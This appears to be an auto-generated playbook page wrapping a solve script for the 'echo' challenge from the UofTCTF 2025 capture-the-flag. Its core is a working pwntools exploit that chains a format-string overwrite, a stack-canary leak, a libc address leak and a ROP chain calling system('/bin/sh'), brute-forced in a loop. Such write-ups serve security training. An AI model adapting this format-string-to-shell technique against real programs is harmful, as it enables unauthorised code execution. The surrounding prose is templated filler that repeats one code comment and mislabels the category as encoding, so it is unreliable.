# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF18808652688E3B`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: echo/solve/solve.py
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/echo/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

r = gdb.debug("./chall", gdbscript="""b *vuln+65""") # less than 1/16 chance for this to succeed for reasons

## Concept

r = gdb.debug("./chall", gdbscript="""b *vuln+65""") # less than 1/16 chance for this to succeed for reasons

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

r = gdb.debug("./chall", gdbscript="""b *vuln+65""") # less than 1/16 chance for this to succeed for reasons

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *

#r = gdb.debug("./chall", gdbscript="""b *vuln+65""")
context.binary = exe = ELF("./chall")
context.log_level = "error"
libc = ELF("./libc.so.6")

again = True
while again:
    try:
        r = process("./chall_patched")
        r.send(b'%21064cz%9$hn'.ljust(17, b'\0')+b'\x18\x80')
        r.send(b'got the thing')
        r.recvuntil(b'z')
        got = r.recv()
        # less than 1/16 chance for this to succeed for reasons
        if b'got the thing' in got:
            print('got')
            again = False
            r.send(b'aa')
            r.recvuntil(b'aa')
            canary = b'\0' + r.recv(7)
            r.recv()
            print(f"{canary.hex() = }")
            r.send(f'%{37}$p'.encode()+b'\0')
            libc.address = int(r.recv(), 16) - libc.symbols['__libc_start_call_main'] - 122
            print(f"{hex(libc.address) = }")

            rop = ROP(libc)
            rop.raw(rop.find_gadget(['ret']))
            rop.system(next(libc.search(b'/bin/sh')))

            r.send(b'a' + canary + b'a'*8 + rop.chain())
            r.interactive()
    except KeyboardInterrupt:
        exit() 
    except:
        r.close()
        pass
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `echo/solve/solve.py`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/echo/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
